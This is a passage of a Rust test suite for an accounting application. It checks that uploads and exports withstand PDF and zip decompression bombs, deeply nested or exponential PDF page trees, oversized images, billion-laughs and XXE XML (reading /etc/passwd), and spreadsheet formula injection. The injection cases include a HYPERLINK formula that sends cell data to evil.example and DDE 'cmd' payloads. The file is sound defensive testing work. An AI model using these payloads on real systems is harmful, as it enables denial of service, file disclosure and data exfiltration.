    let objstm = stream_pdf("/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", &zlib_stored(&nested_pdf(5_000)));
    assert!(!embeddable(&objstm), "deep nesting inside a compressed object stream");
    let shallow = stream_pdf("/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", &zlib_stored(b"10 0 << /A [1 2] >>"));
    assert!(embeddable(&shallow), "an ordinary object stream");
    let bomb = stream_pdf("/Filter /FlateDecode", &zlib_zeros(80 << 20));
    assert!(bomb.len() < 2 << 20, "the bomb is small: {}", bomb.len());
    assert!(!embeddable(&bomb), "a content stream inflating past the limit");
    assert!(embeddable(&stream_pdf("/Filter /FlateDecode", &zlib_zeros(1 << 20))), "an ordinary content stream");
    within("the checks", started, Duration::from_secs(20));
    // What the guard cannot see, the probe (the reader in a child process) does: a page tree thousands deep
    // recurses until the stack overflows, one whose kids repeat is walked 2^40 times (until the probe's time
    // runs out); either stops the child, not this process. A tree that loops the reader notices itself.
    fiscenvo::pdf::set_probe_program(env!("CARGO_BIN_EXE_fiscenvo"));
    let nodes = |kids: &dyn Fn(usize) -> String, n: usize| {
        let tree = (3..3 + n).map(|i| format!("{i} 0 obj\n<< /Type /Pages /Kids [{}] /Count 1 >>\nendobj\n", kids(i)));
        pdf_with(&tree.collect::<String>())
    };
    let looped = pdf_with("3 0 obj\n<< /Type /Pages /Kids [2 0 R] /Count 1 >>\nendobj");
    let deep = nodes(&|i| format!("{} 0 R", i + 1), 2_000);
    let wide = nodes(&|i| format!("{0} 0 R {0} 0 R", i + 1), 40);
    for (what, pdf, refused) in
        [("a page tree that loops", &looped, false), ("2,000 deep", &deep, true), ("2^40 kids", &wide, true)]
    {
        assert!(embeddable(pdf), "{what}: the guard passes it");
        let started = Instant::now();
        let slot = fiscenvo::pdf::ProbeSlot::take().await.unwrap();
        assert_eq!(fiscenvo::pdf::readable(pdf, &slot), !refused, "{what}: the probe");
        within(what, started, Duration::from_secs(40));
    }
    for (what, pdf) in [("a page tree that loops", looped), ("2,000 deep", deep)] {
        let out = bundle(Attachment::Pdf { name: "tree.pdf".into(), bytes: pdf }).await.expect(what);
        assert!(out.starts_with(b"%PDF-"), "{what}: the bundle goes on");
    }
    let slot = fiscenvo::pdf::ProbeSlot::take().await.unwrap();
    assert!(fiscenvo::pdf::readable(PDF, &slot), "an ordinary PDF passes the probe");
    drop(slot);
    use fiscenvo::pdf::declared_pixels;
    assert_eq!(declared_pixels(PNG), Some(1));
    assert_eq!(declared_pixels(&png_of(100_000, 100_000)), Some(10_000_000_000));
    assert_eq!(declared_pixels(&jpeg_of(640, 480)), Some(640 * 480));
    let mut app0 = vec![0xFF, 0xD8, 0xFF, 0xE0, 0, 4, 0, 0];
    app0.extend_from_slice(&jpeg_of(65_535, 65_535)[2..]);
    assert_eq!(declared_pixels(&app0), Some(65_535 * 65_535), "after an APP0 segment");
    let mut vp8l = b"RIFF\0\0\0\0WEBPVP8L\0\0\0\0\x2f".to_vec();
    vp8l.extend_from_slice(&(16_383u32 | (16_383 << 14)).to_le_bytes());
    assert_eq!(declared_pixels(&vp8l), Some(16_384 * 16_384));
    assert_eq!(declared_pixels(b"<svg/>"), None);

    for (what, a) in [
        ("nested PDF", Attachment::Pdf { name: "nested.pdf".into(), bytes: nested_pdf(200_000) }),
        ("object stream", Attachment::Pdf { name: "objstm.pdf".into(), bytes: objstm.clone() }),
        ("Flate bomb", Attachment::Pdf { name: "bomb.pdf".into(), bytes: bomb.clone() }),
        (
            "100k × 100k PNG",
            Attachment::Image { name: "a.png".into(), mime: "image/png".into(), bytes: png_of(100_000, 100_000) },
        ),
        (
            "65k × 65k JPEG",
            Attachment::Image { name: "a.jpg".into(), mime: "image/jpeg".into(), bytes: jpeg_of(65_535, 65_535) },
        ),
    ] {
        let started = Instant::now();
        let out = bundle(a).await.unwrap_or_else(|e| panic!("{what}: {e}"));
        assert!(out.starts_with(b"%PDF-"), "{what}");
        within(what, started, Duration::from_secs(30));
    }

    // End to end: a contract with a nested PDF and one with a huge image, enclosed in a payment justification.
    let Some(w) = world().await else { return };
    let (mut ceo, base) = company(&w, "Bombs").await;
    let oasis = customer(&mut ceo, &base, "Oasis").await;
    let inv = issued_invoice(&mut ceo, &base, &oasis).await;
    let mut contracts = Vec::new();
    for (name, mime, bytes) in [
        ("nested.pdf", "application/pdf", nested_pdf(200_000)),
        ("bomb.pdf", "application/pdf", bomb),
        ("huge.png", "image/png", png_of(100_000, 100_000)),
    ] {
        let r = fetch(
            &ceo,
            "POST",
            &format!("{base}/contracts"),
            Some(&json!({ "filename": name, "file": data_url(mime, &bytes), "customer_id": oasis })),
        )
        .await;
        assert_eq!(r.status, StatusCode::CREATED, "{name}: {}", r.text());
        contracts.push(r.json["id"].clone());
    }
    let started = Instant::now();
    let r = fetch(
        &ceo,
        "POST",
        &format!("{base}/justification/pdf"),
        Some(&json!({ "invoice_id": inv, "contract_ids": contracts })),
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    assert_download("justification pdf", &r);
    within("the justification", started, Duration::from_secs(60));
}

// ---------------------------------------------------------------------------------------------------------
// 5. Zip and XML bombs
// ---------------------------------------------------------------------------------------------------------

/// Nothing inflates an uploaded zip: an Office file is recognised from its central directory only (a 1 GiB
/// workbook bomb is stored as sent), and a backup restore refuses a zip that is not a backup without reading its
/// entries. XML from outside (e-invoices, Tally) refuses DTDs (no entity expansion) and deep nesting quickly.
#[tokio::test]
async fn zip_and_xml_bombs() {
    let Some(w) = world().await else { return };
    let (mut ceo, base) = company(&w, "Zips").await;
    let at = |p: &str| format!("{base}/{p}");
    let bomb = zip_bomb("xl/workbook.xml", 256 << 20);
    assert!(bomb.len() < 1 << 20, "{}", bomb.len());
    let started = Instant::now();
    let r = fetch(
        &ceo,
        "POST",
        &at("files"),
        Some(&json!({ "filename": "book.xlsx", "file": data_url("application/zip", &bomb) })),
    )
    .await;
    assert_clean("xlsx bomb", &r);
    within("the xlsx bomb", started, Duration::from_secs(10));

    // A restore of a zip bomb that is no backup.
    let job = ceo.ok("POST", &at("backup/restore"), None).await;
    let id = job["id"].as_str().unwrap();
    let data = base64::engine::general_purpose::STANDARD.encode(zip_bomb("manifest.json", 64 << 20));
    ceo.ok("POST", &at(&format!("backup/jobs/{id}/chunks")), Some(json!({ "file": 1, "seq": 0, "data": data }))).await;
    let started = Instant::now();
    let r =
        fetch(&ceo, "POST", &at(&format!("backup/jobs/{id}/run")), Some(&json!({ "password": PW, "dry_run": true })))
            .await;
    assert_clean("restore run", &r);
    let mut status = Value::Null;
    for _ in 0..300 {
        status = ceo.ok("GET", &at(&format!("backup/jobs/{id}")), None).await;
        if !["queued", "running", "checking", "restoring"].contains(&status["status"].as_str().unwrap_or("")) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    assert_eq!(status["status"], "failed", "{status}");
    within("the restore check", started, Duration::from_secs(30));

    // XML: billion laughs, external entities and deep nesting, as e-invoices and Tally exports.
    let laughs = "<?xml version=\"1.0\"?><!DOCTYPE l [<!ENTITY a \"aaaaaaaaaa\"><!ENTITY b \"&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;\">\
                  <!ENTITY c \"&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;\"><!ENTITY d \"&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;\">]><Invoice>&d;&d;&d;</Invoice>";
    let xxe = "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><Invoice>&e;</Invoice>";
    let deep = format!("{}{}", "<a>".repeat(200_000), "</a>".repeat(200_000));
    let migration =
        fetch(&ceo, "POST", &at("migrate"), Some(&json!({ "source": "tally", "cutover": "2026-06-30" }))).await;
    for (what, xml) in
        [("billion laughs", laughs.to_string()), ("external entity", xxe.to_string()), ("deep nesting", deep)]
    {
        let started = Instant::now();
        let r = fetch(&ceo, "POST", &at("inbound"), Some(&json!({ "xml": xml, "filename": "x.xml" }))).await;
        assert_clean(&format!("inbound {what}"), &r);
        assert!(!r.text().contains("root:x:0:0"), "{what}: the file was read");
        if let Some(m) = migration.json["id"].as_str() {
            let r = fetch(&ceo, "POST", &at(&format!("migrate/{m}/tally")), Some(&json!({ "xml": xml }))).await;
            assert_clean(&format!("tally {what}"), &r);
        }
        within(what, started, Duration::from_secs(20));
    }
}

// ---------------------------------------------------------------------------------------------------------
// 6. Spreadsheet formula injection
// ---------------------------------------------------------------------------------------------------------

/// Text that starts like a formula (`=`, `+`, `-`, `@`, tab, CR) leaves every CSV export with a leading `'`
/// (OWASP), headers included (custom field labels); negative amounts stay numbers; XLSX writes text as inline
/// strings, never formulas; the FTA Audit File's text fields too.
#[tokio::test]
async fn formula_injection_in_exports() {
    use fiscenvo::filings::csv_cell;
    for (raw, cell) in [
        ("=HYPERLINK(\"http://evil\")", "\"'=HYPERLINK(\"\"http://evil\"\")\""),
        ("+cmd|' /C calc'!A0", "\"'+cmd|' /C calc'!A0\""),
        ("-2+3", "\"'-2+3\""),
        ("@SUM(A1:A9)", "\"'@SUM(A1:A9)\""),
        ("\t=1+1", "\"'\t=1+1\""),
        ("\r=1+1", "\"'\r=1+1\""),
        ("-12.50", "\"-12.50\""),
        ("+5", "\"+5\""),
        ("-inf", "\"'-inf\""),
        ("Oasis", "\"Oasis\""),
    ] {
        assert_eq!(csv_cell(&json!(raw)), cell, "{raw:?}");
    }
    let Some(w) = world().await else { return };
    let (mut ceo, base) = company(&w, "Formulas").await;
    let at = |p: &str| format!("{base}/{p}");
    let evil = "=HYPERLINK(\"http://evil.example/?\"&A1)";
    let label = "@cmd|' /C calc'!A0";
    ceo.ok(
        "PUT",
        &at("custom-fields"),
        Some(json!({ "fields": [{ "key": "tier", "record": "customer", "label": label, "type": "text" }] })),
    )
    .await;
    let oasis = customer(&mut ceo, &base, evil).await;
    ceo.ok(
        "PUT",
        &at(&format!("custom-fields/values/customer/{oasis}")),
        Some(json!({ "values": { "tier": "+1+cmd" } })),
    )
    .await;
    issued_invoice(&mut ceo, &base, &oasis).await;
    let expense = json!({ "date": "2026-11-20", "supplier_name": "-DEWA+cmd", "document_number": "@D1", "description": "=1+1",
                          "category": "utilities", "currency": "AED", "net_amount": "100", "vat_amount": "5", "treatment": "standard" });
    ceo.ok("POST", &at("expenses"), Some(expense)).await;

    let neutral = |what: &str, text: &str| {
        for bad in ["\"=HYPERLINK", "\"@cmd", "\"+1+cmd", "\"-DEWA", "\"@D1", "\"=1+1", ",=", ",@", ",+1", ",-DEWA"] {
            assert!(!text.contains(bad), "{what} has a live formula ({bad}): {text}");
        }
    };
    for f in ["customers.csv", "expenses.csv", "invoices.csv"] {
        let r = get(&ceo, &at(&format!("export/{f}"))).await;
        assert_eq!(r.status, StatusCode::OK, "{f}");
        assert_download(f, &r);
        neutral(f, &r.text());
    }
    assert!(get(&ceo, &at("export/customers.csv")).await.text().contains("\"'=HYPERLINK("), "neutralised, not dropped");

    // A custom report: the custom field's label is a column header.
    let report = json!({ "name": "Tiers", "source": "customers", "columns": ["customer", "cf.tier"] });
    let r = fetch(&ceo, "POST", &at("custom-reports"), Some(&report)).await;
    assert!(r.status.is_success(), "{}", r.text());
    let id = r.json["id"].as_str().unwrap().to_string();
    let csv = get(&ceo, &at(&format!("custom-reports/{id}/export?format=csv"))).await;
    assert_eq!(csv.status, StatusCode::OK);
    neutral("custom report csv", &csv.text());
    assert!(csv.text().contains("\"'@cmd"), "the header is neutralised: {}", csv.text());
    let xlsx = get(&ceo, &at(&format!("custom-reports/{id}/export?format=xlsx"))).await;
    assert_eq!(xlsx.status, StatusCode::OK);
    let sheets: Vec<String> = zip_names(&xlsx.bytes).into_iter().filter(|n| n.starts_with("xl/worksheets/")).collect();
    for s in sheets {
        let xml = zip_entry(&xlsx.bytes, &s);
        assert!(!xml.contains("<f>") && !xml.contains("<f "), "{s} has a formula: {xml}");
        assert!(xml.contains("t=\"inlineStr\"><is><t>=HYPERLINK"), "text cells are inline strings: {xml}");
    }

    // The FTA Audit File (text fields: customer and supplier names, descriptions, numbers).
    let faf = ceo.ok("GET", &at("faf?from=2026-10-01&to=2026-12-31"), None).await;
    let content = faf["content"].as_str().unwrap();
    for line in content.lines() {
        for cell in line.split(',') {
            let number = cell.parse::<f64>().is_ok();
            assert!(number || !cell.starts_with(['=', '+', '-', '@', '\t', '\r']), "FAF cell {cell:?} in {line}");
        }
    }
    assert!(content.contains("'=HYPERLINK"), "{content}");
}
